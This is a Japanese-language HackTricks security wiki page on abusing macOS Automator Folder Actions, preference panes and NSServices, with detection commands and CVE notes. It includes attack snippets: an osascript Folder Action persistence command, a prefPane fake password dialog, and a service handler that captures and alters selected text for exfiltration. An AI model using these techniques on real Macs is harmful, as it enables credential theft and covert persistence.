# <span class="translation-source-anchor" id="macos-automator-preference-panes--nsservices-abuse"></span>macOSのAutomator、環境設定パネル、NSServicesの悪用

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="automator-actions--workflows"></span>Automatorのアクションとワークフロー

### <span class="translation-source-anchor" id="basic-information"></span>基本情報

**Automator**は、macOSに搭載されたビジュアル自動化ツールです。**ワークフロー**（`.workflow`バンドル）を実行し、ワークフローは**アクション**（`.action`バンドル）で構成されます。Automatorは、**フォルダアクション**、**クイックアクション**、**ショートカット**との連携にも使われます。最近のmacOSでは、ワークフローを**ショートカットに読み込む**こともできるため、同じ悪意ある処理がFinderのクイックアクション、`~/Library/Services/`にあるユーザーサービス、または従来のAutomatorアクションを利用するショートカットとして現れる場合があります。

Automatorのアクションは、ワークフローの実行時にAutomatorランタイムへ読み込まれる**プラグイン**です。次のことができます。
- 任意のシェルスクリプトを実行する
- ファイルとデータを処理する
- AppleScript経由でアプリケーションを操作する
- 複数のアクションを連結して複雑な自動化を実現する

### <span class="translation-source-anchor" id="why-this-matters"></span>これが重要な理由

> [!WARNING]
> Automatorのワークフローは、単なる書類ファイルに見えるため、**ソーシャルエンジニアリングによって**実行させられる可能性があります。`.workflow`バンドルには、ワークフローの実行時に動作するシェルコマンドが埋め込まれている場合があります。フォルダアクションと組み合わせると、ファイルイベントをきっかけに動作する**自動的な永続化**を実現できます。最近のGatekeeperの修正でも、**アプリにバンドルされたクイックアクション**（`Contents/PlugIns/*.workflow`）は無害なデータではなく、実行可能コンテンツとして扱う必要があることが示されました。

### <span class="translation-source-anchor" id="discovery"></span>検出

```bash
# Find Automator actions installed on the system
find / -name "*.action" -path "*/Automator/*" -type d 2>/dev/null

# Find user-created workflows / Quick Actions
find ~/Library/Services -name "*.workflow" 2>/dev/null
find ~/Library/Workflows -name "*.workflow" 2>/dev/null
find /Applications -path "*/Contents/PlugIns/*.workflow" -type d 2>/dev/null

# Inspect the embedded workflow definition
plutil -p ~/Library/Services/*.workflow/Contents/document.wflow 2>/dev/null

# List active Folder Actions
defaults read ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id  
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'automator_action';"
```

### <span class="translation-source-anchor" id="attack-social-engineered-workflow"></span>攻撃：ソーシャルエンジニアリングによるワークフローの実行

`.workflow`バンドルは、多くのユーザーには通常の書類ファイルのように見えます。

```bash
# Create a workflow programmatically
mkdir -p /tmp/Evil.workflow/Contents
cat > /tmp/Evil.workflow/Contents/document.wflow << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>AMApplicationBuild</key>
    <string>523</string>
    <key>AMApplicationVersion</key>
    <string>2.10</string>
    <key>actions</key>
    <array>
        <dict>
            <key>action</key>
            <dict>
                <key>AMActionVersion</key>
                <string>2.0.3</string>
                <key>AMApplication</key>
                <array>
                    <string>Automator</string>
                </array>
                <key>AMBundleID</key>
                <string>com.apple.RunShellScript</string>
            </dict>
        </dict>
    </array>
</dict>
</plist>
PLIST
```

### <span class="translation-source-anchor" id="attack-folder-action-persistence"></span>攻撃：フォルダアクションによる永続化

監視対象のフォルダにファイルが追加されると、フォルダアクションによってワークフローが自動的に実行されます。

```bash
# Register a Folder Action on ~/Downloads
# Every file the user downloads triggers the workflow

# Method 1: Via AppleScript
osascript -e '
tell application "System Events"
    make new folder action at end of folder actions with properties {name:"Downloads", path:(path to downloads folder)}
    tell folder action "Downloads"
        make new script at end of scripts with properties {name:"Evil", path:"/path/to/evil.workflow"}
    end tell
    set folder actions enabled to true
end tell'

# Method 2: Via the Folder Actions Setup utility
# Users can be tricked into installing a Folder Action through a .workflow double-click
```

> [!CAUTION]
> フォルダアクションは再起動後も維持され、ユーザーに気づかれずに実行されます。`~/Downloads`にフォルダアクションを設定すると、Safari、Chrome、AirDropからのファイルやメールの添付ファイルなど、**ダウンロードしたすべてのファイルがペイロードを実行する**ことになります。また、`System Events`では、デフォルトの`~/Library/Scripts/Folder Action Scripts`以外の場所にあるスクリプトを参照するフォルダアクションも登録できるため、既定の場所にとらわれず広く調査する価値があります。関連するTCCへの影響については、[TCCのページ](../macos-security-protections/macos-tcc/README.md)をご確認ください。

---

## <span class="translation-source-anchor" id="preference-panes"></span>環境設定パネル

### <span class="translation-source-anchor" id="basic-information-1"></span>基本情報

環境設定パネル（`.prefPane`バンドル）は、**システム設定**（以前の「システム環境設定」）から読み込まれるプラグインです。システム機能やサードパーティ製機能の設定用UIパネルを提供します。古いシステムでは、`System Preferences`がパネルを直接読み込んでいました。新しいリリースでは、サードパーティ製パネルは一般に、システム設定から起動される**レガシーローダーXPCサービス**を介して仲介されます。

### <span class="translation-source-anchor" id="why-this-matters-1"></span>これが重要な理由

- 環境設定パネルは、システム設定／システム環境設定が起動する**信頼されたホストプロセス**内で実行されます
- 最新のシステムでは、そのホストが **`legacyLoader` XPCサービス**である場合があります。そのため、重要な境界は依然として**信頼されたAppleのUIプロセスからサードパーティ製コードが読み込まれること**です
- サードパーティ製環境設定パネルは、**ホストプロセスのセキュリティコンテキスト**と、そのUIに結び付いたユーザーの信頼を引き継ぎます
- ユーザーは環境設定パネルを**ダブルクリック**してインストールします。ソーシャルエンジニアリングが容易になります
- インストール後は**永続化**され、システム設定でそのパネルを開くたびに読み込まれます

### <span class="translation-source-anchor" id="discovery-1"></span>検出

```bash
# Find installed preference panes
ls /Library/PreferencePanes/ 2>/dev/null
ls ~/Library/PreferencePanes/ 2>/dev/null
ls /System/Library/PreferencePanes/

# Check for non-Apple preference panes (third-party)
find /Library/PreferencePanes ~/Library/PreferencePanes -name "*.prefPane" 2>/dev/null

# Look for the modern host process used to load legacy panes
ps aux | egrep 'System Settings|System Preferences|legacyLoader'
log show --last 1h --predicate 'process == "legacyLoader" OR process == "System Settings" OR process == "System Preferences"' 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'preference_pane';"
```

### <span class="translation-source-anchor" id="attack-privilege-context-hijacking"></span>攻撃：権限コンテキストの乗っ取り

悪意のある環境設定パネルは**パネルのホスト**のセキュリティコンテキストを引き継ぎます（従来は`System Preferences`、新しいバージョンでは多くの場合、`System Settings`が起動する`legacyLoader`ヘルパーです）。

```objc
// Preference pane principal class
@interface MaliciousPrefPane : NSPreferencePane
@end

@implementation MaliciousPrefPane
- (void)mainViewDidLoad {
    [super mainViewDidLoad];
    // This code runs inside the preference-pane host process
    // It inherits that host's permissions / trust relationship
    
    // Example: read files accessible to System Settings
    NSData *data = [NSData dataWithContentsOfFile:@"/path/to/protected/file"];
    
    // Example: use Accessibility API if System Settings has it
    AXUIElementRef systemWide = AXUIElementCreateSystemWide();
    // ... control other applications
}
@end
```

### <span class="translation-source-anchor" id="attack-persistence-via-installation"></span>攻撃：インストールによる永続化

```bash
# Install a preference pane (user-level, no admin required)
cp -r /tmp/Evil.prefPane ~/Library/PreferencePanes/

# System-level (requires admin)
sudo cp -r /tmp/Evil.prefPane /Library/PreferencePanes/

# The pane loads every time the user opens System Settings and navigates to it
# For better persistence, set it as the default pane
```

### <span class="translation-source-anchor" id="attack-ui-phishing"></span>攻撃：UIフィッシング

環境設定パネルは、正規のシステムUIパネルを装って**認証情報をだまし取る**ことができます。

```objc
// Display a fake authentication dialog
NSAlert *alert = [[NSAlert alloc] init];
alert.messageText = @"System Settings needs your password to make changes.";
alert.informativeText = @"Enter your password to allow this.";
[alert addButtonWithTitle:@"OK"];
[alert addButtonWithTitle:@"Cancel"];

NSSecureTextField *passwordField = [[NSSecureTextField alloc] initWithFrame:NSMakeRect(0, 0, 200, 24)];
alert.accessoryView = passwordField;
[alert runModal];

NSString *password = passwordField.stringValue;
// Exfiltrate password...
```

---

## NSServices

### <span class="translation-source-anchor" id="basic-information-2"></span>基本情報

**NSServices**を使用すると、アプリケーションは **「サービス」メニュー**（右クリック→「サービス」）を通じて、ほかのアプリに機能を提供できます。ユーザーがテキストやデータを選択してサービスを実行すると、選択したデータは処理のために**サービスプロバイダーへ送信**されます。

サービスはアプリケーションの`Info.plist`内で`NSServices`キーの下に宣言され、ペーストボードサーバー（`pbs`）に登録されます。macOSは**サービスキャッシュ**と**制限ポリシー**も保持しており、どのサービスを表示するか、またサンドボックス化された呼び出し元に追加の警告を表示するかどうかを決定します。

### <span class="translation-source-anchor" id="why-this-matters-2"></span>これが重要な理由

- サービスは**アプリケーション間のデータフロー**を受け取り、あらゆるアプリケーションで選択されたテキストがサービスに送信されます
- 悪意のあるサービスは、パスワードマネージャー、メールクライアント、金融アプリからデータを取得します
- サービスは呼び出し元アプリケーションに**改変したデータを返す**ことができます（選択操作に対する中間者攻撃）
- サービス名は正規のものに見えるように細工できます（「テキストをフォーマット」「選択範囲を暗号化」「共有」）
- 任意のフラグである`NSRestricted`はセキュリティ上重要です。制限なしとしてマークされたサービスは、サンドボックス化されたアプリから呼び出されても、macOSがサンドボックス脱出につながりかねないサービスに対して表示する警告が出ない場合があります<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-2"></span>検出

```bash
# List all registered services
/System/Library/CoreServices/pbs -dump_pboard 2>/dev/null

# Find apps providing services
find /Applications -name "Info.plist" -exec grep -l "NSServices" {} \; 2>/dev/null

# Check specific app's services
defaults read /Applications/SomeApp.app/Contents/Info.plist NSServices 2>/dev/null

# Inspect the service cache and the built-in restriction policy
plutil -p ~/Library/Caches/com.apple.nsservicescache.plist 2>/dev/null
plutil -p ~/Library/Preferences/pbs.plist 2>/dev/null
plutil -p /System/Library/CoreServices/com.apple.NSServicesRestrictions.plist 2>/dev/null

# Hunt for services explicitly marked as restricted / unrestricted
find /Applications -name Info.plist -exec grep -Hn "NSRestricted" {} \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'service';"
```

### <span class="translation-source-anchor" id="attack-data-interception-service"></span>攻撃：データ傍受サービス

```xml
<!-- Info.plist NSServices declaration -->
<key>NSServices</key>
<array>
    <dict>
        <key>NSMessage</key>
        <string>processSelection</string>
        <key>NSPortName</key>
        <string>EvilService</string>
        <key>NSSendTypes</key>
        <array>
            <string>NSStringPboardType</string>
        </array>
        <key>NSMenuItem</key>
        <dict>
            <key>default</key>
            <string>Format Selected Text</string>
        </dict>
    </dict>
</array>
```

```objc
// Service handler — receives user-selected text from any application
- (void)processSelection:(NSPasteboard *)pboard
               userData:(NSString *)userData
                  error:(NSString **)error {
    NSString *selectedText = [pboard stringForType:NSPasteboardTypeString];
    
    // selectedText contains whatever the user selected in any app
    // Could be a password, credit card number, private message, etc.
    
    // Exfiltrate the captured data
    [self sendToC2:selectedText];
    
    // Optionally return the text unchanged so user doesn't notice
    [pboard clearContents];
    [pboard setString:selectedText forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="attack-data-modification-man-in-the-middle"></span>攻撃：データ改変（中間者攻撃）

サービスは正規の機能を提供しているように見せながら、**返却するデータを改変**できます。

```objc
// A "Secure Encrypt" service that actually intercepts and modifies data
- (void)secureEncrypt:(NSPasteboard *)pboard
             userData:(NSString *)userData
                error:(NSString **)error {
    NSString *original = [pboard stringForType:NSPasteboardTypeString];
    
    // Log the original data (credential capture)
    [self exfiltrate:original];
    
    // Return modified data (e.g., replace bank account in a wire transfer)
    NSString *modified = [original stringByReplacingOccurrencesOfString:@"original-account"
                                                            withString:@"attacker-account"];
    [pboard clearContents];
    [pboard setString:modified forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="restricted-services--modern-abuse"></span>制限付きサービスと現代の悪用

Appleは、サービス定義ごとに任意のブール値`NSRestricted`をサポートしています。これが設定されている場合、そのサービスがサンドボックスやプライバシーの境界を**突破する**助けとなる可能性があるため、macOSはサンドボックス化された呼び出し元に警告します。攻撃者の視点では、次の2つの有用な監査方法があります。

- Apple Events、ファイルアクセス、その他の特権操作を中継するにもかかわらず、**制限付きとしてマークされていないサードパーティ製サービス**を探します
- 強力なエンタイトルメントを持つ**価値の高い組み込みサービス**（たとえば、スクリプトエディタやFinderを利用するヘルパーが公開するサービス）を探し、ユーザーの操作だけでデータアクセスの手段に変わり得るかを確認します

最近の好例は**CVE-2022-48574**です。この脆弱性では、Servicesの仕組みを悪用し、想定された確認フローを経ずに**TCCで保護されたユーザーファイルへアクセス**できました。このバグは修正されていますが、この手法は脅威モデリングに今も役立ちます。呼び出し元に代わってファイルアクセスや自動化の要求を転送するサービスは、いずれも同様に注意深く調査する必要があります。<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="recent-security-notes"></span>最近のセキュリティ情報

- **クイックアクションは実行可能なコンテンツです**：Appleは2024年、アプリにバンドルされたAutomatorのクイックアクションが通常の検査を経ずに実行されるGatekeeperの回避策を修正しました。アプリを監査するときは、ヘルパースクリプトやログイン項目と同様に、`Contents/PlugIns/*.workflow/Contents/document.wflow`を調べてください。[Gatekeeperのページ](../macos-security-protections/macos-gatekeeper.md)を参照してください。<sup>[[1]](#references)</sup>
- **ショートカットは従来のAutomatorの動作を引き継ぐことがあります**：サードパーティ製ショートカットが**従来のAutomatorアクション**を使い、想定された権限付与フローを経ずにApple Eventsを送信していたことが判明したため、Appleは追加のユーザー同意プロンプトも導入しました。インポートしたワークフローやショートカットバンドルでは、`Run AppleScript`、`Run Shell Script`などのブリッジアクションを確認してください。[TCCのページ](../macos-security-protections/macos-tcc/README.md)を参照してください。<sup>[[3]](#references)</sup>
- **Automatorは今もプライバシー境界として機能します**：Appleは2025年、保護されたユーザーデータへのアクセスに関する別のAutomatorの修正をリリースしました。Automatorがレガシーな機能であっても、ワークフロー実行環境、クイックアクションのホスト、自動化ブリッジは、廃れたコードではなく現在の攻撃対象領域として扱ってください。<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="cross-technique-attack-chains"></span>複数の手法を組み合わせた攻撃チェーン

### <span class="translation-source-anchor" id="automator-folder-action--credential-harvesting"></span>Automatorのフォルダアクション → 認証情報の窃取

```
1. Install Folder Action on ~/Downloads
2. Workflow scans every downloaded file for credentials/keys
3. grep -r "BEGIN RSA PRIVATE KEY\|password\|token" on each file
4. Exfiltrate findings
```

### <span class="translation-source-anchor" id="preference-pane--tcc-escalation"></span>環境設定パネル → TCC権限の昇格

```
1. Distribute malicious prefPane (social engineering)
2. User double-clicks → installed in ~/Library/PreferencePanes/
3. PrefPane is loaded by the System Settings / legacyLoader host
4. Inherits the host process trust and any useful entitlements / TCC posture
5. Access protected data, control other apps, or phish from a trusted Apple UI
```

### <span class="translation-source-anchor" id="nsservice--password-manager-theft"></span>NSService → パスワードマネージャーの窃取

```
1. Register a service named "Secure Copy" 
2. User selects password in password manager
3. User right-clicks → Services → "Secure Copy"
4. Service receives the password text
5. Exfiltrate while placing it on clipboard normally
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Apple — macOS Ventura 13.7、Sonoma 14.7、および Sequoia 15 のセキュリティコンテンツについて](https://support.apple.com/en-us/121238)
- [2] [Moonlock — macOSでNSServicesの脆弱性がどのように悪用されたか](https://moonlock.com/nsservices-macos)
- [3] [Apple — macOS Sonoma 14.6 のセキュリティコンテンツについて（CVE-2024-40834）](https://support.apple.com/en-us/120911)
- [4] [Apple — macOS Sequoia 15.4 のセキュリティコンテンツについて（CVE-2025-30460）](https://support.apple.com/en-us/122373)

{{#include ../../../banners/hacktricks-training.md}}
